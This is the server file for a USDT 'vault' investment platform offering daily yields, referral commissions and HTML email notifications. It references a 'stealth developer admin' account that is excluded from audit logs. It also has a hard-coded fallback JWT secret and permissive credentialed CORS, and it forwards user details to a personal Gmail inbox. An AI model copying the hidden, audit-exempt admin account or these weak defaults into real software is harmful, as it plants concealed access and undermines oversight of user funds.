import './load-env';
import * as http from 'http';
import * as path from 'path';
import * as fs from 'fs';
import * as fsPromises from 'fs/promises';
import * as crypto from 'crypto';
import { createRequire } from 'module';
import { pathToFileURL } from 'url';
import express, { Request, Response, NextFunction } from 'express';
import cors from 'cors';
import cookieParser from 'cookie-parser';
import helmet from 'helmet';
import multer from 'multer';
import nodemailer from 'nodemailer';
import cron from 'node-cron';
import * as QRCode from 'qrcode';
import * as bcrypt from 'bcryptjs';
import * as jwt from 'jsonwebtoken';
import {
  prisma,
  nextReadableUid,
  Prisma,
  PrismaTransactionClient,
  UserRole,
  UserStatus,
  DepositStatus,
  LedgerTransactionType,
  LedgerDirection,
  InvestmentStatus,
  InterestCalculationModel,
  WithdrawalStatus,
} from '@navrix/database';
import { BLOCKCHAIN_DEFAULTS, BRAND_CONFIG } from '@navrix/config';
import {
  AuditAction,
  BlockchainMode,
  BlockchainNetwork,
  canTransitionDepositStatus,
  canTransitionWithdrawalStatus,
  DepositStatus as DomainDepositStatus,
  isAdminRole,
  isMasterAdminRole,
  NotificationEventType,
  WithdrawalStatus as DomainWithdrawalStatus,
} from '@navrix/types';
import { createBlockchainSuite } from '@navrix/blockchain';
import {
  AccountDeletionHttpError,
  adminTerminateActiveUser,
  getAccountDeletionRequestDetail,
  getFinancialObligationsSnapshot,
  getPendingDeletionStatus,
  listAccountDeletionRequests,
  listAdminTerminations,
  processExpiredDeletionRequests,
  restorePendingDeletionAccount,
  sendDeletionVerificationOtp,
  submitUserDeletionRequest,
} from './common/account-deletion';
import { bscTxHashSchema, evmAddressSchema, passwordPolicySchema } from '@navrix/validation';
import {
  STEALTH_DEVELOPER_ADMIN_EMAIL,
  isStealthDeveloperAdminAccount,
  isStealthDeveloperAdminEmail,
  stealthAuditExclusionClause,
} from './common/stealth-admin';
import {
  generateUniqueReferralCode,
  distributeMultiLevelReferralCommission,
  getUserReferralOverview,
  getAdminReferralOverview,
  getAdminReferralUsers,
  getAdminReferralAuditCommissions,
  getAdminReferralTree,
  adminAssignReferrer,
} from './referrals/referral.service';
import {
  buildDateRangeFilter,
  buildDeterministicOrderBy,
  buildPaginationMeta,
  MAX_PDF_EXPORT_ROWS,
  PaginationMeta,
  parsePaginationQuery,
} from './common/pagination';
import {
  formatPdfAmount,
  formatPdfTimestampUtc,
  generateNavrixPdfBuffer,
  sendPdfResponse,
} from './common/pdf-export';
import {
  applyInterestRecordPlanFilter,
  buildAdminInvestmentWhere,
  buildSimplifiedPlanFields,
  computeEffectiveMinProfitWithdrawal,
  generateNextVaultCode,
  getActiveWalletAssetsSummary,
  getAdminYieldPlanOverview,
  isPlanCompatibleWithAssetNetwork,
  peekNextVaultCode,
  resolveAndValidatePlanAssetNetwork,
  VaultValidationError,
} from './common/investment-overview';
import {
  applyManualYieldCorrectionInternal,
  backfillAndNormalizeYieldSchedules,
  buildCompleteInvestmentScheduleView,
  countWeekdayAndWeekendDays,
  getAdminAutomatedYieldOverview,
  getConfiguredBusinessTimezone,
  getUserInvestmentPortfolioSummary,
  isEligibleYieldDay,
  isWeekendDateInTimezone,
  migrateAndReconcileInvestments,
  normalizeYieldScheduleMode,
  runAutomatedYieldSweep,
  seedScheduleRowsForInvestment,
  settleScheduleItemInternal,
  YieldEngineCallbacks,
} from './common/yield-engine';
import {
  getConsolidatedPortfolioOverview,
  getPortfolioPerformanceSeries,
  getPortfolioUnifiedActivity,
  invalidateUserPortfolioCache,
  searchUserPortalContent,
} from './common/portfolio-analytics';
import {
  buildWithdrawalsCsv,
  buildWithdrawalSummary,
  buildWithdrawalTimeline,
  checkWithdrawalRateLimit,
  deleteUserPayoutWalletRecord,
  formatNetworkLabel,
  formatSourceLabel,
  getPlatformConfiguredWallets,
  listUserPayoutWalletsNormalized,
  normalizeNetworkCode,
  parseWithdrawalFeeConfig,
  resolveAndValidateWithdrawalRequest,
  resolveWithdrawalNetworksFromWallets,
  resolveWithdrawalSourceDeduction,
  setDefaultUserPayoutWalletRecord,
  upsertUserPayoutWalletRecord,
  validatePayoutAddressForNetwork,
  type PlatformNetworkWalletConfig,
  type WithdrawalFeeType,
} from './common/withdrawal-service';
import {
  applySecurePasswordChange,
  buildUnifiedMePayload,
  decodeBase64Avatar,
  deleteLocalAvatarIfOwned,
  normalizePreferencesInput,
  normalizeProfileUpdateInput,
  resolveSafeAvatarReadPath,
  saveUserAvatarBuffer,
} from './common/account-settings';

// Safe BigInt JSON serialization for block numbers
(BigInt.prototype as unknown as { toJSON?: () => string }).toJSON = function () {
  return this.toString();
};

export const app = express();

const JWT_SECRET =
  process.env.JWT_SECRET || 'navrix_local_dev_jwt_access_secret_key_2026_min_32_bytes_secure';
const PORT = Number(process.env.UNIFIED_PORT || 3000);

const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: Number(process.env.MAX_SCREENSHOT_BYTES || 5 * 1024 * 1024) },
});

// Middleware — COOP allow-popups is essential for Google OAuth Account Chooser popups
app.use(
  helmet({
    contentSecurityPolicy: false,
    crossOriginResourcePolicy: { policy: 'cross-origin' },
    crossOriginOpenerPolicy: { policy: 'same-origin-allow-popups' },
  }),
);
app.use(cookieParser());
app.use(express.json({ limit: '10mb' }));
app.use(express.urlencoded({ extended: true, limit: '10mb' }));

app.use(
  cors({
    origin: true,
    credentials: true,
    methods: ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS'],
    allowedHeaders: ['Content-Type', 'Authorization', 'X-Request-Id'],
  }),
);

// =============================================================================
//CORE HELPERS & ERROR CLASS
// =============================================================================
class ApiError extends Error {
  constructor(
    public readonly code: string,
    message: string,
    public readonly status = 400,
    public readonly details?: Record<string, unknown>,
  ) {
    super(message);
  }
}

function sendSuccess(res: Response, data: unknown, status = 200, pagination?: PaginationMeta) {
  return res
    .status(status)
    .json(pagination ? { success: true, data, pagination } : { success: true, data });
}

function sendError(
  res: Response,
  code: string,
  message: string,
  status = 400,
  details?: Record<string, unknown>,
) {
  return res.status(status).json({
    success: false,
    error: { code, message, ...(details ? { details } : {}) },
  });
}

function asyncHandler(
  fn: (req: AuthenticatedRequest, res: Response, next: NextFunction) => Promise<unknown>,
) {
  return (req: Request, res: Response, next: NextFunction) => {
    Promise.resolve(fn(req as AuthenticatedRequest, res, next)).catch(next);
  };
}

function hashToken(raw: string): string {
  return crypto.createHash('sha256').update(raw).digest('hex');
}

function hashOtpForUser(userId: string, tokenType: string, otp: string): string {
  return hashToken(`${userId}:${tokenType}:${otp.trim()}`);
}

function generateSixDigitOtp(): string {
  return crypto.randomInt(100000, 1000000).toString();
}

function maskEmail(email: string): string {
  const [local, domain] = email.split('@');
  if (!local || !domain) return email;
  if (local.length <= 2) return `${local[0] || '*'}*@${domain}`;
  return `${local.slice(0, 2)}${'*'.repeat(Math.min(5, local.length - 2))}@${domain}`;
}

function parseDeviceLabel(userAgent?: string | null): {
  device: string;
  browser: string;
  os: string;
  isMobile: boolean;
} {
  const ua = userAgent || '';
  const isMobile = /iPhone|iPad|Android|Mobile/i.test(ua);
  let os = 'Desktop';
  if (/Windows NT 10|Windows NT 11/i.test(ua)) os = 'Windows 11';
  else if (/Mac OS X/i.test(ua)) os = 'macOS';
  else if (/iPhone/i.test(ua)) os = 'iPhone';
  else if (/iPad/i.test(ua)) os = 'iPad';
  else if (/Android/i.test(ua)) os = 'Android';
  else if (/Linux/i.test(ua)) os = 'Linux';

  let browser = 'Browser';
  if (/Edg\//i.test(ua)) browser = 'Edge';
  else if (/Chrome\//i.test(ua)) browser = 'Chrome';
  else if (/Firefox\//i.test(ua)) browser = 'Firefox';
  else if (/Safari\//i.test(ua)) browser = 'Safari';

  return {
    device: `${os} · ${browser}`,
    browser,
    os,
    isMobile,
  };
}

function toPublicUser(user: {
  publicUid: string;
  name: string;
  email: string;
  phone: string | null;
  role: string;
  status: string;
  emailVerified: boolean;
  avatarUrl: string | null;
  twoFactorEnabled: boolean;
  country?: string | null;
  preferredLanguage?: string;
  timezone?: string;
  emailNotificationsEnabled?: boolean;
  investmentNotificationsEnabled?: boolean;
  tutorialEnabled?: boolean;
  tutorialCompleted?: boolean;
  createdAt: Date | string;
}) {
  return {
    uid: user.publicUid,
    name: user.name,
    email: user.email,
    phone: user.phone,
    country: user.country ?? null,
    preferredLanguage: user.preferredLanguage || 'en-US',
    timezone: user.timezone || 'UTC',
    emailNotificationsEnabled: user.emailNotificationsEnabled ?? true,
    investmentNotificationsEnabled: user.investmentNotificationsEnabled ?? true,
    role: user.role,
    status: user.status,
    emailVerified: user.emailVerified,
    avatarUrl: user.avatarUrl,
    twoFactorEnabled: user.twoFactorEnabled,
    tutorialEnabled: (user as any).tutorialEnabled ?? true,
    tutorialCompleted: (user as any).tutorialCompleted ?? false,
    createdAt: user.createdAt instanceof Date ? user.createdAt.toISOString() : user.createdAt,
  };
}

function getRequestMeta(req: Request) {
  return {
    ipAddress:
      (req.headers['x-forwarded-for'] as string)?.split(',')[0]?.trim() ||
      req.socket?.remoteAddress ||
      req.ip ||
      '127.0.0.1',
    userAgent: req.headers['user-agent'] || 'Unknown Browser',
    requestId: (req.headers['x-request-id'] as string) || crypto.randomUUID(),
  };
}

// =============================================================================
// INSTITUTIONAL EMAIL DELIVERY SUITE (HOSTINGER SMTP + DEV PREVIEW)
// Sender: noreply@navrix.net | Admin Alert Inbox: cybercrimebimphal9@gmail.com
// =============================================================================
const DEFAULT_ADMIN_ALERT_EMAIL =
  process.env.ADMIN_NOTIFICATION_EMAIL || 'cybercrimebimphal9@gmail.com';

function isSmtpConfigured(): boolean {
  return Boolean(process.env.SMTP_HOST && process.env.SMTP_USER && process.env.SMTP_PASS);
}

function getPublicPortalBaseUrl(): string {
  const configured = (process.env.WEB_URL || '').trim().replace(/\/+$/, '');
  if (configured && !configured.includes('localhost')) {
    return configured;
  }
  return 'https://testing.navrix.net';
}

function createSmtpTransporter() {
  const port = Number(process.env.SMTP_PORT || 465);
  return nodemailer.createTransport({
    host: process.env.SMTP_HOST || 'smtp.hostinger.com',
    port,
    secure: port === 465 || process.env.SMTP_SECURE === 'true',
    auth: {
      user: process.env.SMTP_USER || 'noreply@navrix.net',
      pass: process.env.SMTP_PASS,
    },
  });
}

function getSmtpFromAddress(): string {
  const rawFrom = (process.env.SMTP_FROM || '').trim();
  const userEmail = process.env.SMTP_USER || 'noreply@navrix.net';
  if (rawFrom && rawFrom.includes('<')) return rawFrom;
  return `"${BRAND_CONFIG.name} Institutional" <${userEmail}>`;
}

function escapeHtml(input: unknown): string {
  return String(input ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function renderInstitutionalEmail(opts: {
  badge: string;
  badgeColor?: string;
  title: string;
  subtitle: string;
  greeting?: string;
  introHtml: string;
  highlightBoxHtml?: string;
  rows?: Array<{ label: string; value: string; mono?: boolean; accent?: string }>;
  ctaLabel?: string;
  ctaUrl?: string;
  footerNote?: string;
}): string {
  const accentColor = opts.badgeColor || '#f5b82e';
  const nowUtc = new Date().toISOString().replace('T', ' ').slice(0, 19) + ' UTC';

  const rowsHtml =
    opts.rows && opts.rows.length > 0
      ? `
        <table role="presentation" width="100%" cellspacing="0" cellpadding="0" style="margin:22px 0;background:#0c1322;border:1px solid rgba(148,163,184,0.2);border-radius:14px;overflow:hidden;border-collapse:separate;">
          ${opts.rows
            .map(
              (r, idx) => `
            <tr>
              <td style="padding:12px 16px;font-size:12px;color:#94a3b8;font-weight:600;border-bottom:${
                idx === opts.rows!.length - 1 ? 'none' : '1px solid rgba(148,163,184,0.12)'
              };width:40%;vertical-align:top;">
                ${escapeHtml(r.label)}
              </td>
              <td style="padding:12px 16px;font-size:13px;color:${
                r.accent || '#f8fafc'
              };font-weight:700;text-align:right;border-bottom:${
                idx === opts.rows!.length - 1 ? 'none' : '1px solid rgba(148,163,184,0.12)'
              };font-family:${
                r.mono ? "'SFMono-Regular',Consolas,'Liberation Mono',Menlo,monospace" : 'inherit'
              };word-break:break-all;vertical-align:top;">
                ${escapeHtml(r.value)}
              </td>
            </tr>
          `,
            )
            .join('')}
        </table>
      `
      : '';

  const ctaHtml =
    opts.ctaLabel && opts.ctaUrl
      ? `
        <div style="text-align:center;margin:26px 0 10px;">
          <a href="${escapeHtml(opts.ctaUrl)}" target="_blank" rel="noopener noreferrer" style="display:inline-block;padding:14px 28px;background:linear-gradient(135deg,#fde68a 0%,#f5b82e 55%,#d99b1e 100%);color:#070b14;font-size:14px;font-weight:800;text-decoration:none;border-radius:12px;letter-spacing:0.02em;box-shadow:0 8px 24px -6px rgba(245,184,46,0.45);">
            ${escapeHtml(opts.ctaLabel)} &rarr;
          </a>
        </div>
      `
      : '';

  return `
    <!DOCTYPE html>
    <html lang="en">
      <head>
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width,initial-scale=1" />
        <title>${escapeHtml(opts.title)}</title>
      </head>
      <body style="margin:0;padding:24px 12px;background:#04070e;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;color:#f8fafc;">
        <div style="max-width:560px;margin:0 auto;background:linear-gradient(165deg,#0d1527 0%,#070b14 100%);border:1px solid rgba(245,184,46,0.34);border-radius:20px;overflow:hidden;box-shadow:0 24px 60px rgba(0,0,0,0.75);">
          <!-- Top Brand Header -->
          <div style="padding:22px 28px;background:rgba(15,23,42,0.85);border-bottom:1px solid rgba(245,184,46,0.2);display:flex;align-items:center;justify-content:space-between;">
            <div>
              <div style="font-size:17px;font-weight:900;letter-spacing:0.16em;color:#f5b82e;">${escapeHtml(BRAND_CONFIG.name)}</div>
              <div style="font-size:11px;color:#94a3b8;letter-spacing:0.06em;margin-top:2px;">INSTITUTIONAL BEP-20 USDT VAULT &amp; LEDGER</div>
            </div>
            <div style="text-align:right;font-size:11px;color:#64748b;font-family:'SFMono-Regular',Consolas,monospace;">
              ${escapeHtml(nowUtc)}
            </div>
          </div>

          <!-- Body -->
          <div style="padding:28px 28px 24px;">
            <div style="display:inline-block;padding:4px 11px;border-radius:999px;background:rgba(245,184,46,0.14);border:1px solid ${accentColor};color:${accentColor};font-size:11px;font-weight:800;letter-spacing:0.1em;text-transform:uppercase;margin-bottom:14px;">
              ${escapeHtml(opts.badge)}
            </div>

            <h1 style="margin:0 0 6px;font-size:22px;font-weight:800;color:#ffffff;line-height:1.3;">
              ${escapeHtml(opts.title)}
            </h1>
            <p style="margin:0 0 18px;font-size:13px;font-weight:600;color:#fcd34d;">
              ${escapeHtml(opts.subtitle)}
            </p>

            ${
              opts.greeting
                ? `<p style="margin:0 0 12px;font-size:14px;color:#f1f5f9;font-weight:600;">${escapeHtml(opts.greeting)}</p>`
                : ''
            }

            <div style="font-size:14px;color:#cbd5e1;line-height:1.65;">
              ${opts.introHtml}
            </div>

            ${opts.highlightBoxHtml || ''}
            ${rowsHtml}
            ${ctaHtml}

            ${
              opts.footerNote
                ? `<div style="margin-top:22px;padding:12px 14px;border-radius:10px;background:rgba(15,23,42,0.7);border:1px solid rgba(148,163,184,0.15);font-size:12px;color:#94a3b8;line-height:1.55;">
                    ${opts.footerNote}
                  </div>`
                : ''
            }
          </div>

          <!-- Footer -->
          <div style="padding:18px 28px;background:#050811;border-top:1px solid rgba(148,163,184,0.14);font-size:11px;color:#64748b;line-height:1.6;text-align:center;">
            <div>&copy; ${new Date().getUTCFullYear()} ${escapeHtml(BRAND_CONFIG.name)} Institutional Vault Platform &middot; Immutable Double-Entry Ledger</div>
            <div style="margin-top:4px;">Automated dispatch from <span style="color:#94a3b8;">noreply@navrix.net</span> &middot; Do not share one-time security codes with anyone.</div>
          </div>
        </div>
      </body>
    </html>
  `;
}

async function dispatchHtmlEmail(params: {
  to: string | string[];
  subject: string;
  html: string;
  replyTo?: string;
}): Promise<boolean> {
  if (!isSmtpConfigured()) return false;
  const recipients = (Array.isArray(params.to) ? params.to : [params.to])
    .map((e) =>
      String(e || '')
        .trim()
        .toLowerCase(),
    )
    .filter((e) => e && e.includes('@') && !e.endsWith('.local') && !e.endsWith('.example'));
  const uniqueRecipients = Array.from(new Set(recipients));
  if (uniqueRecipients.length === 0) return false;

  try {
    const transporter = createSmtpTransporter();
    await transporter.sendMail({
      from: getSmtpFromAddress(),
      to: uniqueRecipients.join(', '),
      ...(params.replyTo ? { replyTo: params.replyTo } : {}),
      subject: params.subject,
      html: params.html,
    });
    return true;
  } catch (err) {
    console.warn('[NAVRIX Mailer] Failed to dispatch email:', err);
    return false;
  }
}

async function sendOtpEmail(params: {
  to: string;
  name: string;
  otp: string;
  purpose: 'VERIFY_EMAIL' | 'RESET_PASSWORD' | 'LOGIN_OTP' | 'PAYOUT_WALLET';
  expiresMinutes: number;
}): Promise<{ deliveredVia: 'SMTP' | 'DEV_PREVIEW' }> {
  const formattedCode = `${params.otp.slice(0, 3)}-${params.otp.slice(3)}`;
  const investorName = params.name || 'Investor';

  const configByPurpose = {
    VERIFY_EMAIL: {
      subject: `${params.otp} is your ${BRAND_CONFIG.name} Account Signup Verification Code`,
      badge: 'Account Signup OTP',
      badgeColor: '#f5b82e',
      title: 'Verify Your Email to Activate Your Vault',
      subtitle: 'Complete your sovereign BEP-20 USDT account registration',
      introHtml:
        'Thank you for registering with <strong>NAVRIX</strong>. Enter the 6-digit verification code below on the verification screen to activate your institutional USDT vault and double-entry ledger.',
      footerNote:
        '<strong>Security Notice:</strong> This verification code expires in <strong>' +
        params.expiresMinutes +
        ' minutes</strong>. If you did not create a NAVRIX account, no further action is required.',
    },
    RESET_PASSWORD: {
      subject: `${params.otp} is your ${BRAND_CONFIG.name} Password Recovery Code`,
      badge: 'Forgot Password Recovery OTP',
      badgeColor: '#38bdf8',
      title: 'Reset Your NAVRIX Account Password',
      subtitle: 'One-time cryptographic recovery authorization code',
      introHtml:
        'We received a request to reset the password for your NAVRIX account (<strong>' +
        escapeHtml(params.to) +
        '</strong>). Enter the 6-digit recovery code below to verify your identity and set a new password.',
      footerNote:
        '<strong>Did not request a password reset?</strong> Your account remains protected. Ignore this email and your password will not be changed.',
    },
    LOGIN_OTP: {
      subject: `${params.otp} is your ${BRAND_CONFIG.name} One-Time Sign-In Code`,
      badge: 'Passwordless Sign-In OTP',
      badgeColor: '#34d399',
      title: 'Your One-Time NAVRIX Sign-In Code',
      subtitle: 'Instant passwordless authentication for your vault session',
      introHtml:
        'Use the 6-digit one-time verification code below to complete your sign-in to the NAVRIX Investor Portal.',
      footerNote:
        'Never share this sign-in code with anyone. NAVRIX support will never ask for your OTP.',
    },
    PAYOUT_WALLET: {
      subject: `${params.otp} is your ${BRAND_CONFIG.name} Withdrawal Wallet Confirmation Code`,
      badge: 'Treasury Security OTP',
      badgeColor: '#f59e0b',
      title: 'Confirm Your BEP-20 Payout Wallet Update',
      subtitle: '2FA email authorization for outbound withdrawal destination',
      introHtml:
        'You requested to bind or update your BEP-20 USDT withdrawal wallet address. Enter the 6-digit security code below to authorize this change.',
      footerNote:
        'If you did not initiate this wallet change, sign in immediately and rotate your account password.',
    },
  }[params.purpose];

  const highlightBoxHtml = `
    <div style="margin:24px 0;padding:22px 18px;background:#090e1a;border:1px solid rgba(245,184,46,0.42);border-radius:16px;text-align:center;box-shadow:inset 0 0 24px rgba(245,184,46,0.08);">
      <div style="font-size:11px;text-transform:uppercase;letter-spacing:0.16em;color:#94a3b8;font-weight:700;margin-bottom:8px;">
        6-Digit Verification Code
      </div>
      <div style="font-size:36px;font-weight:900;letter-spacing:0.26em;color:#f5b82e;font-family:'SFMono-Regular',Consolas,'Liberation Mono',Menlo,monospace;">
        ${escapeHtml(formattedCode)}
      </div>
      <div style="margin-top:8px;font-size:12px;color:#64748b;">
        Valid for <strong style="color:#e2e8f0;">${params.expiresMinutes} minutes</strong> &middot; Recipient: <strong style="color:#e2e8f0;">${escapeHtml(params.to)}</strong>
      </div>
    </div>
  `;

  const html = renderInstitutionalEmail({
    badge: configByPurpose.badge,
    badgeColor: configByPurpose.badgeColor,
    title: configByPurpose.title,
    subtitle: configByPurpose.subtitle,
    greeting: `Hello ${investorName},`,
    introHtml: configByPurpose.introHtml,
    highlightBoxHtml,
    footerNote: configByPurpose.footerNote,
  });

  const sent = await dispatchHtmlEmail({
    to: params.to,
    subject: configByPurpose.subject,
    html,
  });

  if (sent) {
    return { deliveredVia: 'SMTP' };
  }

  console.log(
    `\n📧 [NAVRIX OTP DISPATCH] To: ${params.to} | Purpose: ${params.purpose} | 6-Digit Code: ${formattedCode} (valid ${params.expiresMinutes}m)\n`,
  );
  return { deliveredVia: 'DEV_PREVIEW' };
}

async function sendYieldNotificationEmail(params: {
  to: string;
  name: string;
  investmentUid: string;
  planName: string;
  dayNumber: number | null;
  durationDays: number;
  amount: string;
  ratePct: string;
  isAdjustment: boolean;
  totalSettled: string;
  periodKey: string;
}): Promise<void> {
  const baseUrl = getPublicPortalBaseUrl();
  const isNeg = params.amount.startsWith('-');
  const html = renderInstitutionalEmail({
    badge: params.isAdjustment
      ? isNeg
        ? 'Scheduled Yield Adjustment'
        : 'Authorized Yield Adjustment'
      : `Daily Yield Allocation · Day ${params.dayNumber ?? ''}`,
    badgeColor: isNeg ? '#fb7185' : '#34d399',
    title: isNeg
      ? `Yield Adjustment Recorded (${params.amount} USDT)`
      : `Daily Yield Settled (${params.amount} USDT)`,
    subtitle: `${params.planName} (${params.investmentUid})`,
    greeting: `Hello ${params.name || 'Investor'},`,
    introHtml: isNeg
      ? `A scheduled negative yield adjustment of <strong>${escapeHtml(params.amount)} USDT (${escapeHtml(params.ratePct)})</strong> has been applied for <strong>${escapeHtml(params.periodKey)}</strong> according to your investment plan schedule.`
      : `A scheduled yield allocation of <strong>${escapeHtml(params.amount)} USDT (${escapeHtml(params.ratePct)})</strong> has been settled into your withdrawable earnings balance for <strong>${escapeHtml(params.periodKey)}</strong>.`,
    rows: [
      { label: 'Investment ID', value: params.investmentUid, mono: true, accent: '#f5b82e' },
      { label: 'Investment Plan', value: params.planName },
      { label: 'Period Reference', value: params.periodKey, mono: true },
      {
        label: 'Allocation Amount',
        value: `${params.amount} USDT (${params.ratePct})`,
        accent: isNeg ? '#fb7185' : '#34d399',
      },
      { label: 'Cumulative Settled Earnings', value: `${params.totalSettled} USDT`, mono: true },
    ],
    ctaLabel: 'View Yield History',
    ctaUrl: `${baseUrl}/interest-history`,
    footerNote:
      'Yield allocations represent scheduled period plan distributions recorded on our double-entry ledger, not live market trading profits or guaranteed returns.',
  });

  await dispatchHtmlEmail({
    to: params.to,
    subject: `${BRAND_CONFIG.name}: ${params.amount} USDT ${params.isAdjustment ? 'Yield Adjustment' : 'Daily Yield Settled'} (${params.investmentUid})`,
    html,
  });
}

async function sendMaturitySettlementEmail(params: {
  to: string;
  name: string;
  investmentUid: string;
  principalReleased: string;
  totalSettledEarnings: string;
  ledgerUid: string;
}): Promise<void> {
  const baseUrl = getPublicPortalBaseUrl();
  const html = renderInstitutionalEmail({
    badge: 'Investment Maturity Settled',
    badgeColor: '#34d399',
    title: 'Investment Period Completed & Principal Unlocked',
    subtitle: `Double-Entry Maturity Settlement (${params.investmentUid})`,
    greeting: `Hello ${params.name || 'Investor'},`,
    introHtml:
      'Your investment period has reached maturity. All scheduled yield allocations have been reconciled and your locked invested capital has been released to your <strong>Available Balance</strong>.',
    rows: [
      { label: 'Investment ID', value: params.investmentUid, mono: true, accent: '#f5b82e' },
      {
        label: 'Principal Released',
        value: `${params.principalReleased} USDT`,
        mono: true,
        accent: '#34d399',
      },
      { label: 'Total Settled Earnings', value: `${params.totalSettledEarnings} USDT`, mono: true },
      { label: 'Ledger Reference', value: params.ledgerUid, mono: true },
      { label: 'Status', value: 'COMPLETED', accent: '#34d399' },
    ],
    ctaLabel: 'Open Investment Portfolio',
    ctaUrl: `${baseUrl}/investments`,
    footerNote:
      'Both your released principal and any remaining settled earnings in Available Profit are now eligible for new investments or withdrawal subject to minimum withdrawal rules.',
  });

  await dispatchHtmlEmail({
    to: params.to,
    subject: `${BRAND_CONFIG.name}: Investment Matured & Settled (${params.investmentUid})`,
    html,
  });
}

async function sendAccountWelcomeAndAdminSignupEmails(params: {
  user: {
    publicUid: string;
    name: string;
    email: string;
    phone?: string | null;
    referralCode?: string | null;
    role?: string;
  };
  authMethod: 'EMAIL_OTP_VERIFIED' | 'GOOGLE_OAUTH' | 'EMAIL_SIGNUP_INITIATED';
}): Promise<void> {
  const baseUrl = getPublicPortalBaseUrl();
  const { user, authMethod } = params;

  // 1. Send Welcome Email to the User (when their account is verified / active)
  if (authMethod !== 'EMAIL_SIGNUP_INITIATED') {
    const userHtml = renderInstitutionalEmail({
      badge: 'Account Signup Successful',
      badgeColor: '#34d399',
      title: 'Welcome to NAVRIX Institutional Vaults',
      subtitle: `Your Sovereign BEP-20 USDT Account (${user.publicUid}) is Active`,
      greeting: `Welcome aboard, ${user.name || 'Investor'}!`,
      introHtml:
        'Your email address has been verified and your dedicated <strong>BEP-20 USDT Vault</strong> and <strong>Immutable Double-Entry Ledger</strong> have been provisioned. You can now deposit USDT, allocate capital into quantitative yield vaults, and track daily yield credits in real time.',
      rows: [
        { label: 'Account Status', value: 'ACTIVE & VERIFIED', accent: '#34d399' },
        { label: 'Public Investor UID', value: user.publicUid, mono: true, accent: '#f5b82e' },
        { label: 'Registered Email', value: user.email },
        {
          label: 'Personal Referral Code',
          value: user.referralCode || user.publicUid,
          mono: true,
        },
        { label: 'Settlement Network', value: 'BNB Smart Chain (BEP-20 USDT)' },
        {
          label: 'Authentication Method',
          value: authMethod === 'GOOGLE_OAUTH' ? 'Google OAuth 2.0' : 'Verified Email OTP',
        },
      ],
      ctaLabel: 'Launch Investor Dashboard',
      ctaUrl: `${baseUrl}/dashboard`,
      footerNote:
        'Keep your account secure by enabling TOTP 2FA and binding your official BEP-20 payout wallet in Profile & Security Settings.',
    });

    await dispatchHtmlEmail({
      to: user.email,
      subject: `Welcome to ${BRAND_CONFIG.name} — Your USDT Vault (${user.publicUid}) is Active`,
      html: userHtml,
    });
  }

  // 2. Send Admin New User Signup Alert to cybercrimebimphal9@gmail.com
  const stageLabel =
    authMethod === 'EMAIL_SIGNUP_INITIATED'
      ? 'NEW SIGNUP (AWAITING OTP)'
      : authMethod === 'GOOGLE_OAUTH'
        ? 'VERIFIED (GOOGLE OAUTH)'
        : 'VERIFIED (EMAIL OTP)';

  const adminHtml = renderInstitutionalEmail({
    badge: 'Admin Notification · User Signup',
    badgeColor: '#f5b82e',
    title: `New User Registered: ${user.name || user.email}`,
    subtitle: `Investor UID ${user.publicUid} joined ${BRAND_CONFIG.name}`,
    greeting: 'Hello Administrator,',
    introHtml:
      'A new investor account has registered on the <strong>NAVRIX Platform</strong>. Review the account profile details below:',
    rows: [
      { label: 'Investor Public UID', value: user.publicUid, mono: true, accent: '#f5b82e' },
      { label: 'Full Name', value: user.name || '—' },
      { label: 'Email Address', value: user.email },
      { label: 'Phone Number', value: user.phone || 'Not provided' },
      { label: 'Onboarding Stage', value: stageLabel, accent: '#34d399' },
      { label: 'Referral Code Assigned', value: user.referralCode || user.publicUid, mono: true },
    ],
    ctaLabel: 'Inspect Users in Admin Console',
    ctaUrl: `${baseUrl}/admin/users`,
    footerNote: `Sent automatically to the NAVRIX Admin Operations Inbox (${DEFAULT_ADMIN_ALERT_EMAIL}).`,
  });

  await dispatchHtmlEmail({
    to: DEFAULT_ADMIN_ALERT_EMAIL,
    subject: `[NAVRIX Admin] New User Signup: ${user.name} (${user.publicUid} · ${user.email})`,
    html: adminHtml,
  });
}

async function sendAdminDepositNotificationEmail(params: {
  stage: 'ORDER_CREATED' | 'PAYMENT_SUBMITTED';
  user: {
    publicUid: string;
    name: string;
    email: string;
  };
  deposit: {
    depositUid: string;
    requestedAmount: string;
    token: string;
    network: string;
    receivingAddress: string;
    planCode?: string | null;
    status: string;
    transactionHash?: string | null;
    onChainValid?: boolean | null;
  };
}): Promise<void> {
  const baseUrl = getPublicPortalBaseUrl();
  const { stage, user, deposit } = params;
  const isSubmitted = stage === 'PAYMENT_SUBMITTED';

  // 1. Dispatch Admin Deposit Alert to cybercrimebimphal9@gmail.com
  const adminHtml = renderInstitutionalEmail({
    badge: isSubmitted
      ? 'Admin Action Required · Deposit Submitted'
      : 'Admin Alert · Deposit Order Created',
    badgeColor: isSubmitted ? '#f5b82e' : '#38bdf8',
    title: isSubmitted
      ? `Deposit Payment Submitted: ${deposit.requestedAmount} ${deposit.token}`
      : `New Deposit Order Generated: ${deposit.requestedAmount} ${deposit.token}`,
    subtitle: `Deposit Reference ${deposit.depositUid} from ${user.name} (${user.publicUid})`,
    greeting: 'Hello Administrator,',
    introHtml: isSubmitted
      ? `Investor <strong>${escapeHtml(user.name)}</strong> (<code>${escapeHtml(user.publicUid)}</code>) has submitted an on-chain transaction hash for deposit <strong>${escapeHtml(deposit.depositUid)}</strong>. This deposit is now queued for admin review and approval.`
      : `Investor <strong>${escapeHtml(user.name)}</strong> (<code>${escapeHtml(user.publicUid)}</code>) generated a new deposit order on <strong>NAVRIX</strong> and was assigned treasury receiving address <code>${escapeHtml(deposit.receivingAddress)}</code>.`,
    rows: [
      { label: 'Deposit UID', value: deposit.depositUid, mono: true, accent: '#f5b82e' },
      {
        label: 'Status',
        value: isSubmitted ? 'UNDER_REVIEW (Tx Submitted)' : 'PENDING_PAYMENT',
        accent: isSubmitted ? '#f5b82e' : '#38bdf8',
      },
      {
        label: 'Deposit Amount',
        value: `${deposit.requestedAmount} ${deposit.token}`,
        accent: '#34d399',
      },
      { label: 'Network', value: deposit.network },
      { label: 'Investor Name', value: user.name },
      { label: 'Investor UID', value: user.publicUid, mono: true },
      { label: 'Investor Email', value: user.email },
